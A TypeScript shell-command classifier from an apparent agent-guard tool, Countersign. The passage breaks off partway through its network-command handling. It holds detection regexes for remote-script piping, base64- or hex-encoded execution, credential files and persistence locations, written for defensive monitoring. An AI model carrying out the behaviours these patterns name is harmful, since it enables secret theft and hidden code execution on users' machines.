/**
 * Deterministic shell classifier: turns a command line into the risky actions it would take.
 *
 * It is deliberately conservative and simple: split on control operators, tokenize with quotes,
 * unwrap wrappers (sudo, env, bash -c, xargs, ...), then match the program and its flags.
 * Anything it doesn't recognise becomes a plain `shell::exec`, which policies normally allow.
 * It never runs anything. It does read the local script or npm script a command would run, so the
 * real work can't hide one step away.
 */
import { existsSync, readFileSync } from "node:fs";
import { isAbsolute, join } from "node:path";
import type { Action } from "./actions";
import { packageScript, readScript, scanCode, type CodeHooks } from "./code-scan";

/** Split a command line into simple commands on ; && || | & and newlines, outside quotes. */
export function splitCommands(src: string): string[] {
  const out: string[] = [];
  let cur = "";
  let q: '"' | "'" | null = null;
  // Inside $( ... ) or backticks the operators belong to the inner command, which is classified on its own.
  let depth = 0;
  let tick = false;
  for (let i = 0; i < src.length; i++) {
    const c = src[i]!;
    if (q) {
      if (c === "\\" && q === '"' && i + 1 < src.length) {
        cur += c + src[++i];
        continue;
      }
      if (c === q) q = null;
      cur += c;
      continue;
    }
    if (c === '"' || c === "'") {
      q = c;
      cur += c;
      continue;
    }
    if (c === "\\" && i + 1 < src.length && /[\s"'\\$`;|&]/.test(src[i + 1]!)) {
      cur += c + src[++i];
      continue;
    }
    if ((c === "$" || c === "<") && src[i + 1] === "(") {
      depth++;
      cur += c + src[++i];
      continue;
    }
    if (c === ")" && depth > 0) depth--;
    if (c === "`") tick = !tick;
    if (depth > 0 || tick) {
      cur += c;
      continue;
    }
    if (c === ";" || c === "\n" || c === "|" || c === "&") {
      // Redirections such as 2>&1 or &> are not separators.
      if (c === "&" && (src[i - 1] === ">" || src[i + 1] === ">")) {
        cur += c;
        continue;
      }
      if ((c === "|" || c === "&") && src[i + 1] === c) i++;
      out.push(cur);
      cur = "";
      continue;
    }
    cur += c;
  }
  out.push(cur);
  return out.map((s) => s.trim()).filter(Boolean);
}

/** Shell-like tokenizer: whitespace separated, quotes grouped and removed, backslash escapes kept literal. */
export function tokenize(src: string): string[] {
  const out: string[] = [];
  let cur = "";
  let has = false;
  let q: '"' | "'" | null = null;
  for (let i = 0; i < src.length; i++) {
    const c = src[i]!;
    if (q) {
      if (c === q) q = null;
      // In double quotes a backslash only escapes $ ` " and \ (as in POSIX shells), so Windows paths survive.
      else if (c === "\\" && q === '"' && i + 1 < src.length && /[$`"\\]/.test(src[i + 1]!)) cur += src[++i];
      else cur += c;
      continue;
    }
    if (c === '"' || c === "'") {
      q = c;
      has = true;
      continue;
    }
    if (c === "\\" && i + 1 < src.length && /[\s"'\\$`]/.test(src[i + 1]!)) {
      cur += src[++i];
      has = true;
      continue;
    }
    if (/\s/.test(c)) {
      if (has || cur) out.push(cur);
      cur = "";
      has = false;
      continue;
    }
    cur += c;
    has = true;
  }
  if (has || cur) out.push(cur);
  return out;
}

const base = (p: string) => p.replace(/\\/g, "/").split("/").pop()!.toLowerCase().replace(/\.exe$/, "");

/** `files: false` is a sandbox: nothing on disk is read (no scripts, package.json or existence checks), for hosted checks. */
export type ShellContext = { cwd: string; home?: string; files?: boolean };

/** Where a path points, relative to the project. */
export function pathInfo(raw: string, ctx: ShellContext) {
  const p = raw.replace(/\\/g, "/");
  const home = (ctx.home ?? "").replace(/\\/g, "/").replace(/\/$/, "");
  const cwd = ctx.cwd.replace(/\\/g, "/").replace(/\/$/, "");
  const root = /^(\/|~\/?|\$HOME\/?|[A-Za-z]:\/?|\/\*|~\/\*|\*|\.\/?\*?|\.\.\/?)$/.test(p) || p === home || p === `${home}/` || p === cwd;
  let abs = p;
  if (p.startsWith("~") || p.startsWith("$HOME")) abs = home + p.replace(/^(~|\$HOME)/, "");
  const isAbs = abs.startsWith("/") || /^[A-Za-z]:\//.test(abs);
  const escapes = !isAbs && /(^|\/)\.\.(\/|$)/.test(p);
  const outside = escapes || (isAbs && !(abs.toLowerCase() + "/").startsWith(cwd.toLowerCase() + "/"));
  return { path: raw, root, outside };
}

const SECRET_FILE = /(^|\/)(\.env(\.[\w.-]+)?|[\w.-]+\.env(\.[\w.-]+)?|[\w.-]*(secret|token|apikey|api_key)s?(\.[\w]+)?|id_(rsa|ed25519|ecdsa|dsa)|\.netrc|\.pgpass|credentials(\.json)?|.*\.pem|.*\.key|.*\.p12|\.npmrc|\.pypirc|kubeconfig|config\.json)$|(^|\/)\.(ssh|aws|gnupg|kube|docker|config\/gcloud)(\/|$)/i;
const SYSTEM_PATH = /^(\/etc|\/usr|\/bin|\/sbin|\/boot|\/System|C:\/Windows)(\/|$)|(^|\/)\.(bashrc|zshrc|profile|bash_profile|zprofile)$|(^|\/)\.ssh\/authorized_keys$/i;

/** Places where a file starts running by itself later: login, boot, schedules, git hooks. */
const PERSIST_PATH = /(^|\/)Library\/(LaunchAgents|LaunchDaemons)\/|(^|\/)\.config\/(autostart|systemd\/user)\/|^\/etc\/(systemd\/system|init\.d|cron\.[a-z]+|crontab|rc\.local)|(^|\/)\.git\/hooks\/|Start Menu\/Programs\/Startup\/|(^|\/)\.(bashrc|zshrc|profile|bash_profile|zprofile|zshenv|bash_login)$|(^|\/)\.config\/fish\/config\.fish$|(^|\/)\.ssh\/(authorized_keys|config|rc)$|(^|\/)Documents\/(Windows)?PowerShell\/.*profile\.ps1$/i;

/** Countersign's own files and the agent settings that switch it on. */
const GUARD_HOME_PATH = /(^|\/)\.countersign(\/|$)(?!policy\.ya?ml$)/i;
const AGENT_SETTINGS_PATH = /(^|\/)\.claude\/(settings(\.local)?\.json|hooks\/|plugins\/)|(^|\/)\.gemini\/(settings\.json|config\/hooks\.json|extensions\/countersign)|(^|\/)\.agents\/hooks\.json$|(^|\/)\.cursor\/hooks\.json$|(^|\/)\.codex\/(config\.toml|hooks)|(^|\/)\.openclaw\/(openclaw\.json|extensions\/countersign)/i;
const POLICY_PATH = /(^|\/)\.countersign\/policy\.ya?ml$/i;

const slash = (p: string) => p.replace(/\\/g, "/");
/** Templates such as .env.example are committed on purpose and hold no real values. */
const TEMPLATE = /\.(example|sample|template|dist|defaults?|tmpl|schema)$|(^|\/)\.env\.(example|sample|template)\b/i;
export const isSecretPath = (p: string) => SECRET_FILE.test(slash(p)) && !TEMPLATE.test(slash(p));
export const isSystemPath = (p: string) => SYSTEM_PATH.test(slash(p));
export const isPersistencePath = (p: string) => PERSIST_PATH.test(slash(p));
/** "home": Countersign's data (log, sessions, settings). "settings": an agent's hook settings. "policy": a project policy. */
export function guardPathKind(p: string, ctx: ShellContext): "home" | "settings" | "policy" | null {
  const s = slash(p);
  const custom = process.env.COUNTERSIGN_HOME ? slash(process.env.COUNTERSIGN_HOME).replace(/\/$/, "") : "";
  // Project policy files live in <project>/.countersign/; the user-wide one lives in the guard's home.
  if (POLICY_PATH.test(s)) {
    const home = slash(ctx.home ?? "").replace(/\/$/, "");
    const abs = s.startsWith("~") ? home + s.slice(1) : s;
    return home && abs.toLowerCase() === `${home}/.countersign/policy.yaml`.toLowerCase() ? "home" : "policy";
  }
  if (GUARD_HOME_PATH.test(s) || (custom && (s.toLowerCase() + "/").startsWith(custom.toLowerCase() + "/"))) return "home";
  if (AGENT_SETTINGS_PATH.test(s)) return "settings";
  return null;
}

/** Temp folders count as scratch space, not as "outside the project". */
const TEMP = /^(\/tmp|\/var\/tmp|\/private\/tmp|\/dev\/null|nul|\$TMPDIR|\$env:TEMP|%TEMP%|[A-Za-z]:\/Users\/[^/]+\/AppData\/Local\/Temp|[A-Za-z]:\/Windows\/Temp)(\/|$)/i;
export const isTempPath = (p: string) => TEMP.test(slash(p));

/** A write worth a closer look: system, secrets, persistence or Countersign's own files. Ordinary writes return null. */
export function notableWrite(path: string, ctx: ShellContext): Action | null {
  if (!path || isTempPath(path) || /^&?\d*$/.test(path)) return null;
  const guarded = guardPathKind(path, ctx);
  const system = isSystemPath(path);
  const secret = isSecretPath(path);
  const persist = isPersistencePath(path);
  if (!guarded && !system && !secret && !persist) return null;
  // Creating a new .env from the shell is ordinary setup; overwriting one that has real values is not.
  if (secret && !guarded && !system && !persist && ctx.files !== false && !existsSync(isAbsolute(path) ? path : join(ctx.cwd, path))) return null;
  return { tool: "fs::write", args: { path, outside: pathInfo(path, ctx).outside ? 1 : 0, secret: secret ? 1 : 0, system: system ? 1 : 0, persist: persist ? 1 : 0, ...(guarded ? { guarded } : {}), via: "shell" } };
}

const REBUILDABLE = /(^|\/)(node_modules|dist|build|out|\.next|\.nuxt|\.turbo|\.cache|\.parcel-cache|coverage|target|__pycache__|\.pytest_cache|\.venv|venv|\.tox|bin\/Debug|obj|\.svelte-kit|\.expo|tmp|\.tmp)\/?$/i;

const PROTECTED_BRANCHES = new Set(["main", "master", "production", "prod", "release"]);
const SQL_DANGER = /\b(drop\s+(table|database|schema)|truncate\s+(table\s+)?\w|delete\s+from\s+[\w."]+\s*(;|$|returning)|alter\s+table\s+[\w."]+\s+drop)/i;

function hostOf(arg: string): string | null {
  const m = arg.match(/^(?:[a-z]+:\/\/)?(?:[^@/\s]+@)?([a-z0-9.-]+\.[a-z]{2,}|localhost|\d+\.\d+\.\d+\.\d+)(?::\d+)?/i);
  return m ? m[1]!.toLowerCase() : null;
}
const local = (h: string | null) => !h || h === "localhost" || h.startsWith("127.") || h === "0.0.0.0";

/** The commands inside $( ... ), <( ... ) and backticks, which run before the outer command sees their output. */
export function substitutions(src: string): string[] {
  const out: string[] = [];
  let q: string | null = null;
  for (let i = 0; i < src.length; i++) {
    const c = src[i]!;
    if (q === "'") {
      if (c === "'") q = null;
      continue;
    }
    if (c === "'" && !q) {
      q = "'";
      continue;
    }
    if (c === "\\") {
      i++;
      continue;
    }
    if ((c === "$" || c === "<" || c === ">") && src[i + 1] === "(" && src[i + 2] !== "(") {
      let d = 1;
      let j = i + 2;
      for (; j < src.length && d > 0; j++) {
        if (src[j] === "(") d++;
        else if (src[j] === ")") d--;
      }
      out.push(src.slice(i + 2, j - 1));
      i = j - 1;
      continue;
    }
    if (c === "`") {
      const j = src.indexOf("`", i + 1);
      if (j > i) {
        out.push(src.slice(i + 1, j));
        i = j;
      }
    }
  }
  return out.filter((s) => s.trim());
}

const B64_DECODE = /\b(?:base64\s+(?:-d|--decode|-D|-di)|b64decode|FromBase64String|atob|openssl\s+(?:enc\s+-d\s+)?(?:-a\s+)?base64\s+-d)\b/i;
const EXEC_SINK = /\|\s*(?:sudo\s+)?(?:ba|z|da|k)?sh\b|\beval\b|\bexec\s*\(|\biex\b|invoke-expression|\b(?:ba|z)?sh\s+-c\b|\bpython[\d.]*\s+-c\b|\bnode\s+-e\b|\bsource\s+\/dev\/stdin|\.\s+\/dev\/stdin/i;

const printable = (s: string) => s.length > 0 && [...s].filter((ch) => /[\x20-\x7e\t\r\n]/.test(ch)).length / s.length > 0.9;

/** Code hidden as base64 or hex that the command decodes and runs. Returned decoded, so it can be checked like any other. */
export function decodeHidden(command: string): string[] {
  const out: string[] = [];
  if (B64_DECODE.test(command) && EXEC_SINK.test(command)) {
    for (const m of command.matchAll(/[A-Za-z0-9+/]{8,}={0,2}/g)) {
      const text = Buffer.from(m[0], "base64").toString("utf8");
      if (printable(text)) out.push(text);
    }
  }
  const hex = command.match(/(?:\\x[0-9a-fA-F]{2}){4,}/g);
  if (hex && EXEC_SINK.test(command)) for (const h of hex) out.push(h.replace(/\\x([0-9a-fA-F]{2})/g, (_, x: string) => String.fromCharCode(parseInt(x, 16))));
  return out.slice(0, 5);
}

/** Classify one shell command line into actions. */
export function classifyShell(command: string, ctx: ShellContext, depth = 0): Action[] {
  const actions: Action[] = [];
  const parts = splitCommands(command);
  // curl ... | sh: running a script straight from the internet.
  if (/\b(curl|wget|iwr|invoke-webrequest)\b[^|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|\biex\s*\(?\s*\(?\s*(new-object|iwr|irm|invoke-restmethod)/i.test(command)) {
    actions.push({ tool: "exec::remote_script", args: { command: command.slice(0, 300) } });
  }
  if (depth < 3) {
    for (const hidden of decodeHidden(command)) {
      actions.push({ tool: "exec::obfuscated", args: { decoded: hidden.slice(0, 200) } });
      actions.push(...classifyShell(hidden, ctx, depth + 1).filter((a) => a.tool !== "shell::exec"));
      actions.push(...scanCode(hidden, codeHooks(ctx, depth + 1)));
    }
    for (const inner of substitutions(command)) actions.push(...classifyShell(inner, ctx, depth + 1).filter((a) => a.tool !== "shell::exec"));
  }
  for (const part of parts) actions.push(...classifySimple(tokenize(part), ctx, depth));
  if (!actions.length) actions.push({ tool: "shell::exec", args: { command: command.slice(0, 500) } });
  return dedupe(actions);
}

const dedupe = (actions: Action[]) => {
  const seen = new Set<string>();
  return actions.filter((a) => {
    const k = `${a.tool}:${JSON.stringify(a.args)}`;
    return seen.has(k) ? false : (seen.add(k), true);
  });
};

function deleteAction(paths: string[], recursive: boolean, ctx: ShellContext): Action {
  const infos = paths.map((p) => pathInfo(p, ctx));
  const rebuildable = paths.length > 0 && paths.every((p) => REBUILDABLE.test(p.replace(/\\/g, "/")));
  const guarded = paths.map((p) => guardPathKind(p, ctx)).find(Boolean);
  return {
    tool: "fs::delete",
    args: {
      paths: paths.slice(0, 20),
      recursive: recursive ? 1 : 0,
      // A folder tree that can't simply be rebuilt (node_modules, dist and caches can).
      tree: recursive && !rebuildable ? 1 : 0,
      root: infos.some((i) => i.root) ? 1 : 0,
      outside: infos.some((i) => i.outside && !isTempPath(i.path)) ? 1 : 0,
      secret: paths.some(isSecretPath) ? 1 : 0,
      count: 1,
      ...(guarded ? { guarded } : {}),
    },
  };
}

function codeHooks(ctx: ShellContext, depth: number): CodeHooks {
  return {
    shell: (cmd) => (depth < 3 ? classifyShell(cmd, ctx, depth + 1) : []),
    del: (paths, recursive) => deleteAction(paths, recursive, ctx),
    isSecretPath,
    hostOf,
  };
}

const INTERPRETERS: Record<string, RegExp> = {
  python: /^-c$/,
  python3: /^-c$/,
  py: /^-c$/,
  node: /^(-e|--eval|-p|--print)$/,
  deno: /^eval$/,
  bun: /^(-e|--eval)$/,
  ruby: /^-e$/,
  perl: /^-[eE]$/,
  php: /^-r$/,
};

/** Splits redirections off the words: `> file`, `2>>log`, `< input`, `&>out`. */
function redirections(tokens: string[]) {
  const words: string[] = [];
  const writes: string[] = [];
  const reads: string[] = [];
  for (let i = 0; i < tokens.length; i++) {
    const tk = tokens[i]!;
    const m = tk.match(/^(\d*|&)(>>?|<)(.*)$/);
    if (m && !tk.startsWith("<(") && !tk.startsWith(">(")) {
      const target = m[3] || tokens[++i] || "";
      if (target && !target.startsWith("&")) (m[2] === "<" ? reads : writes).push(target);
      continue;
    }
    words.push(tk);
  }
  return { words, writes, reads };
}

/** Values that follow these flags are not package names. */
const VALUE_FLAGS = /^(-r|-c|-e|-i|-f|-t|-p|--requirement|--constraint|--editable|--index-url|--extra-index-url|--find-links|--registry|--target|--prefix|--root|--python|--package|--filter|--workspace|-w|--with|--from|--save-prefix|--tag)$/;

function installAction(eco: string, how: "install" | "run", specs: string[], line: string): Action | null {
  const custom = /--(?:extra-)?index-url|\s-i\s+https?:|--registry\s*=?\s*(?!https:\/\/registry\.npmjs\.org)\S|--find-links/.test(line);
  const urls = specs.filter((s) => /^(https?:|git\+|git:|github:|gitlab:)/.test(s) || /\.(whl|tgz|tar\.gz)$/.test(s));
  const packages = specs.filter((s) => !urls.includes(s)).slice(0, 30);
  if (!packages.length && !urls.length && !custom) return null;
  return { tool: how === "run" ? "pkg::run" : "pkg::install", args: { ecosystem: eco, packages, urls: urls.slice(0, 10), custom_index: custom ? 1 : 0 } };
}

/** Package names after a subcommand, skipping flags and the values they take. */
function specsAfter(args: string[], from: number): string[] {
  const out: string[] = [];
  for (let i = from; i < args.length; i++) {
    const a = args[i]!;
    if (VALUE_FLAGS.test(a)) {
      i++;
      continue;
    }
    if (a.startsWith("-")) continue;
    out.push(a);
  }
  return out;
}

function packageActions(prog: string, args: string[], ctx: ShellContext): Action[] {
  const cwd = ctx.cwd;
  const line = args.join(" ");
  const sub = args.find((a) => !a.startsWith("-")) ?? "";
  const at = args.indexOf(sub);
  const out: (Action | null)[] = [];
  if (["npm", "pnpm", "yarn", "bun"].includes(prog)) {
    if (["i", "install", "add"].includes(sub)) out.push(installAction("npm", "install", specsAfter(args, at + 1), line));
    else if ((prog === "pnpm" || prog === "yarn") && sub === "dlx") out.push(installAction("npm", "run", specsAfter(args, at + 1).slice(0, 1), line));
    else if (prog === "npm" && (sub === "exec" || sub === "x")) out.push(installAction("npm", "run", specsAfter(args, at + 1).slice(0, 1), line));
  } else if (prog === "npx" || prog === "bunx") {
    const pi = args.findIndex((a) => a === "-p" || a === "--package");
    out.push(installAction("npm", "run", pi >= 0 ? [args[pi + 1] ?? ""] : specsAfter(args, 0).slice(0, 1), line));
  } else if (["pip", "pip3"].includes(prog) && sub === "install") {
    const specs = specsAfter(args, at + 1);
    const ri = args.findIndex((a) => a === "-r" || a === "--requirement");
    if (ri >= 0 && ctx.files !== false) specs.push(...requirements(args[ri + 1] ?? "", cwd));
    out.push(installAction("pypi", "install", specs, line));
  } else if (prog === "uv") {
    if (sub === "pip" && args[at + 1] === "install") out.push(installAction("pypi", "install", specsAfter(args, at + 2), line));
    else if (sub === "add") out.push(installAction("pypi", "install", specsAfter(args, at + 1), line));
    else if (sub === "tool" && ["install", "run"].includes(args[at + 1] ?? "")) out.push(installAction("pypi", args[at + 1] === "run" ? "run" : "install", specsAfter(args, at + 2).slice(0, 1), line));
  } else if (prog === "uvx" || (prog === "pipx" && sub === "run")) {
    out.push(installAction("pypi", "run", specsAfter(args, prog === "uvx" ? 0 : at + 1).slice(0, 1), line));
  } else if ((prog === "pipx" && sub === "install") || (["poetry", "pdm", "rye", "hatch"].includes(prog) && sub === "add")) {
    out.push(installAction("pypi", "install", specsAfter(args, at + 1), line));
  } else if (prog === "cargo" && ["add", "install"].includes(sub)) out.push(installAction("crates", "install", specsAfter(args, at + 1), line));
  else if (prog === "gem" && sub === "install") out.push(installAction("rubygems", "install", specsAfter(args, at + 1), line));
  else if (prog === "go" && ["get", "install"].includes(sub)) out.push(installAction("go", "install", specsAfter(args, at + 1), line));
  return out.filter((a): a is Action => a !== null);
}

function requirements(file: string, cwd: string): string[] {
  try {
    const full = isAbsolute(file) ? file : join(cwd, file);
    return readFileSync(full, "utf8")
      .split("\n")
      .map((l) => l.replace(/#.*/, "").trim())
      .filter((l) => l && !l.startsWith("-"))
      .slice(0, 200);
  } catch {
    return [];
  }
}

/** Anything that makes a program start by itself later: cron, scheduled tasks, Run keys, launch agents, services. */
function persistenceAction(prog: string, args: string[], line: string): Action | null {
  const hit =
    (prog === "crontab" && !args.some((a) => /^-[lr]$/.test(a))) ||
    (prog === "schtasks" && /\/create\b/i.test(line)) ||
    (prog === "reg" && /^add$/i.test(args[0] ?? "") && /\\(Run|RunOnce|RunServices|Winlogon|Image File Execution Options)\b/i.test(line)) ||
    (/^(new-itemproperty|set-itemproperty)$/.test(prog) && /\\CurrentVersion\\Run/i.test(line)) ||
    (/^(register-scheduledtask|new-scheduledtask)$/.test(prog)) ||
    (prog === "launchctl" && /^(load|bootstrap|enable|submit)$/.test(args[0] ?? "")) ||
    (prog === "systemctl" && args.includes("enable")) ||
    (prog === "update-rc.d" && args.includes("enable")) ||
    (prog === "chkconfig" && args.includes("on")) ||
    (prog === "sc" && /^create$/i.test(args[0] ?? "")) ||
    (prog === "new-service");
  return hit ? { tool: "sys::persistence", args: { command: `${prog} ${args.slice(0, 4).join(" ")}`.slice(0, 160) } } : null;
}

function classifySimple(tokens: string[], ctx: ShellContext, depth: number): Action[] {
  const r = redirections(tokens);
  const pre: Action[] = [];
  for (const w of r.writes) {
    const a = notableWrite(w, ctx);
    if (a) pre.push(a);
  }
  const secretInputs = r.reads.filter(isSecretPath);
  if (secretInputs.length) pre.push({ tool: "secret::read", args: { paths: secretInputs.slice(0, 10) } });
  return [...pre, ...classifyWords(r.words, ctx, depth)];
}

function classifyWords(tokens: string[], ctx: ShellContext, depth: number): Action[] {
  let t = [...tokens];
  // Unwrap wrappers that just run another command.
  for (;;) {
    while (t.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(t[0]!)) t.shift();
    const p = t[0] ? base(t[0]) : "";
    // `env` or `printenv` on its own prints every variable, API keys included.
    if (p === "env" && t.slice(1).every((x) => x.startsWith("-") || /^[A-Za-z_][A-Za-z0-9_]*=/.test(x))) return [{ tool: "secret::read", args: { paths: ["environment"] } }];
    if (["sudo", "doas", "nohup", "time", "nice", "command", "exec", "xargs", "env", "stdbuf", "timeout", "watch", "caffeinate", "unbuffer"].includes(p)) {
      t.shift();
      while (t.length && (t[0]!.startsWith("-") || /^\d+[smhd]?$/.test(t[0]!) || /^[A-Za-z_][A-Za-z0-9_]*=/.test(t[0]!))) t.shift();
      continue;
    }
    if (["bash", "sh", "zsh", "dash"].includes(p) && t.includes("-c") && depth < 3) {
      const inner = t[t.indexOf("-c") + 1];
      return inner ? classifyShell(inner, ctx, depth + 1) : [];
    }
    if (["powershell", "pwsh"].includes(p) && depth < 3) {
      // -EncodedCommand (any prefix of it: -e, -enc, -ec) carries base64 UTF-16 that nobody can read at a glance.
      const e = t.findIndex((x) => /^-(e|ec|en|enc|enco|encod|encode|encoded|encodedc\w*)$/i.test(x));
      if (e >= 0 && t[e + 1]) {
        const decoded = Buffer.from(t[e + 1]!, "base64").toString("utf16le");
        return [{ tool: "exec::obfuscated", args: { decoded: decoded.slice(0, 200) } }, ...classifyShell(decoded, ctx, depth + 1).filter((a) => a.tool !== "shell::exec")];
      }
      const i = t.findIndex((x) => /^-(c|command)$/i.test(x));
      if (i >= 0) return classifyShell(t.slice(i + 1).join(" "), ctx, depth + 1);
      const f = t.findIndex((x) => /^-(f|file)$/i.test(x));
      const script = f >= 0 && t[f + 1] && ctx.files !== false ? readScript(t[f + 1]!, ctx.cwd) : null;
      if (script) return classifyShell(script.text, ctx, depth + 1);
    }
    break;
  }
  if (!t.length) return [];
  const prog = base(t[0]!);
  const args = t.slice(1);
  const flags = args.filter((a) => a.startsWith("-"));
  const operands = args.filter((a) => !a.startsWith("-"));
  const has = (...f: string[]) => flags.some((x) => f.includes(x) || (/^-[a-zA-Z]+$/.test(x) && f.some((y) => /^-[a-zA-Z]$/.test(y) && x.includes(y[1]!))));
  const out: Action[] = [];
  const del = (paths: string[], recursive: boolean) => out.push(deleteAction(paths, recursive, ctx));
  const write = (path: string | undefined) => {
    const a = path ? notableWrite(path, ctx) : null;
    if (a) out.push(a);
  };

  // Inline code (python -c, node -e, ...) and local scripts are read, so a delete or upload can't hide in them.
  const interp = INTERPRETERS[prog.replace(/[\d.]+$/, "")] ?? INTERPRETERS[prog];
  if (interp && depth < 3) {
    const ci = args.findIndex((a) => interp.test(a));
    const code = ci >= 0 ? args[ci + 1] : undefined;
    const file = ci < 0 ? args.find((a) => !a.startsWith("-") && /\.\w+$/.test(a)) : undefined;
    const script = file && ctx.files !== false ? readScript(file, ctx.cwd) : null;
    if (code) out.push(...scanCode(code, codeHooks(ctx, depth)));
    else if (script) out.push(...scanCode(script.text, codeHooks(ctx, depth)));
    if (args[0] === "-m" && /^pip3?$/.test(args[1] ?? "")) out.push(...packageActions("pip", args.slice(2), ctx));
  }
  if (["bash", "sh", "zsh", "dash", "source", "."].includes(prog) && depth < 3) {
    const file = args.find((a) => !a.startsWith("-"));
    const script = file && ctx.files !== false ? readScript(file, ctx.cwd) : null;
    if (script) out.push(...classifyShell(script.text, ctx, depth + 1).filter((a) => a.tool !== "shell::exec"));
  }
  // npm run build, pnpm clean, yarn deploy: the script's real command comes from package.json.
  if (["npm", "pnpm", "yarn", "bun"].includes(prog) && depth < 3) {
    const sub = operands[0] ?? "";
    const name = ["run", "run-script"].includes(sub) ? operands[1] : prog !== "npm" && !["install", "i", "add", "remove", "exec", "dlx", "x", "create", "init", "test", "publish"].includes(sub) ? sub : sub === "test" ? "test" : undefined;
    const script = name && ctx.files !== false ? packageScript(name, ctx.cwd) : null;
    if (script) out.push(...classifyShell(script, ctx, depth + 1).filter((a) => a.tool !== "shell::exec"));
  }
  out.push(...packageActions(prog, args, ctx));
  const persist = persistenceAction(prog, args, args.join(" "));
  if (persist) out.push(persist);

  switch (prog) {
    case "rm":
    case "rmdir":
    case "unlink":
    case "shred":
      del(operands, prog === "rmdir" || has("-r", "-R", "--recursive"));
      break;
    case "remove-item":
    case "rd":
    case "del":
    case "erase":
    case "ri":
      del(operands, flags.some((f) => /^-r(ecurse)?$/i.test(f) || /^\/s$/i.test(f)) || args.some((a) => /^\/s$/i.test(a)));
      break;
    case "find":
      if (args.includes("-delete") || (args.includes("-exec") && args.some((a) => base(a) === "rm"))) del(operands.slice(0, 1).length ? operands.slice(0, 1) : ["."], true);
      break;
    case "git": {
      const sub = operands[0];
      if (sub === "push") {
        const refs = operands.slice(2);
        const force = has("-f", "--force", "--force-with-lease", "--force-if-includes", "--mirror") || refs.some((r) => r.startsWith("+")) || flags.includes("--delete") || refs.some((r) => r.startsWith(":"));
        const branch = (refs[refs.length - 1] ?? "").replace(/^\+/, "").split(":").pop() ?? "";
        out.push({ tool: "git::push", args: { remote: operands[1] ?? "", branch, force: force ? 1 : 0, protected: PROTECTED_BRANCHES.has(branch) ? 1 : 0 } });
      } else if ((sub === "reset" && has("--hard")) || (sub === "clean" && has("-f", "--force")) || (sub === "checkout" && operands.includes(".")) || (sub === "restore" && !has("--staged"))) {
        out.push({ tool: "git::discard", args: { command: `git ${args.join(" ")}`.slice(0, 200) } });
      } else if (sub === "branch" && has("-D", "--delete")) {
        out.push({ tool: "git::delete_branch", args: { branches: operands.slice(1) } });
      } else if (sub === "add" && operands.slice(1).some(isSecretPath)) {
        out.push({ tool: "secret::commit", args: { paths: operands.slice(1).filter(isSecretPath).slice(0, 10) } });
      } else if (sub === "filter-branch" || sub === "filter-repo" || (sub === "rebase" && has("--root"))) {
        out.push({ tool: "git::rewrite_history", args: {} });
      }
      break;
    }
    case "psql":
    case "mysql":
    case "sqlite3":
    case "mongosh":
    case "cockroach":
    case "clickhouse-client": {
      const sql = args.join(" ");
      if (SQL_DANGER.test(sql) || /\.drop(Database)?\(\)|\.deleteMany\(\{\s*\}\)/.test(sql)) out.push({ tool: "db::destructive", args: { client: prog, statement: sql.slice(0, 200) } });
      break;
    }
    case "dropdb":
    case "dropuser":
      out.push({ tool: "db::destructive", args: { client: prog, statement: args.join(" ").slice(0, 200) } });
      break;
    case "prisma":
    case "npx":
    case "pnpm":
    case "yarn":
    case "bunx":
    case "rails":
    case "rake":
    case "php":
    case "python":
    case "python3":
    case "dotnet":
    case "npm": {
      const line = args.join(" ");
      if (/\b(migrate\s+reset|db\s+push\s+--(force-reset|accept-data-loss)|drizzle-kit\s+push\b.*--force|db:drop|db:reset|migrate:fresh|migrate:reset|database\s+drop|flush\b.*--no-input|ef\s+database\s+drop|supabase\s+db\s+reset)\b/i.test(line)) {
        out.push({ tool: "db::destructive", args: { client: prog, statement: line.slice(0, 200) } });
      }
      if (/^(publish|release)\b/.test(line) || /\bnpm\s+publish\b/.test(line) || /\bchangeset\s+publish\b/.test(line)) out.push({ tool: "pkg::publish", args: { registry: prog } });
      break;
    }
    case "cargo":
    case "twine":
    case "gem":
    case "poetry":
      if (["publish", "upload", "push"].includes(operands[0] ?? "")) out.push({ tool: "pkg::publish", args: { registry: prog } });
      break;
    case "terraform":
    case "tofu":
    case "pulumi":
      if (["apply", "destroy", "up", "import", "state"].includes(operands[0] ?? "")) {
        out.push({ tool: "infra::change", args: { tool: prog, command: operands[0], destroy: operands[0] === "destroy" || has("-destroy") ? 1 : 0 } });
      }
      break;
    case "kubectl":
    case "helm":
    case "oc":
      if (["delete", "apply", "replace", "patch", "scale", "drain", "uninstall", "rollout", "cordon", "edit"].includes(operands[0] ?? "")) {
        out.push({ tool: "infra::change", args: { tool: prog, command: operands[0], destroy: ["delete", "uninstall", "drain"].includes(operands[0] ?? "") ? 1 : 0 } });
      }
      break;
    case "aws":
    case "gcloud":
    case "az":
    case "doctl":
    case "flyctl":
    case "fly":
    case "railway":
    case "render":
    case "supabase":
    case "neonctl":
    case "wrangler":
    case "firebase":
    case "vercel":
    case "netlify":
    case "heroku":
    case "gsutil":
    case "rclone": {
      const line = args.join(" ");
      // rb is "remove bucket" (aws s3 rb, gsutil rb); rmdirs, deletefile and purge are rclone's deletes.
      // rclone sync deletes whatever the destination has that the source doesn't.
      const destroy = /\b(delete|destroy|terminate|remove|rm|rb|rmdirs?|deletefile|purge|deprovision)\b/i.test(line) || (prog === "rclone" && operands[0] === "sync");
      const change = destroy || /\b(create|update|deploy|put|set|apply|scale|attach|detach|promote|--prod)\b/i.test(line);
      if (change) out.push({ tool: "infra::change", args: { tool: prog, command: operands.slice(0, 3).join(" "), destroy: destroy ? 1 : 0 } });
      break;
    }
    case "docker":
      if (/^(system|volume|image|container|network)$/.test(operands[0] ?? "") && /^(prune|rm)$/.test(operands[1] ?? "")) out.push({ tool: "infra::change", args: { tool: "docker", command: operands.slice(0, 2).join(" "), destroy: 1 } });
      break;
    case "gh":
      if (operands[0] === "repo" && operands[1] === "delete") out.push({ tool: "git::delete_repo", args: { repo: operands[2] ?? "" } });
      else if (operands[0] === "release" && operands[1] === "create") out.push({ tool: "pkg::publish", args: { registry: "github" } });
      else if (operands[0] === "pr" && operands[1] === "merge") out.push({ tool: "git::merge", args: { pr: operands[2] ?? "" } });
      break;
    case "curl":
    case "wget":
    case "http":
    case "invoke-webrequest":
    case "invoke-restmethod":
    case "iwr":
    case "irm": {
      const host = operands.map(hostOf).find(Boolean) ?? null;
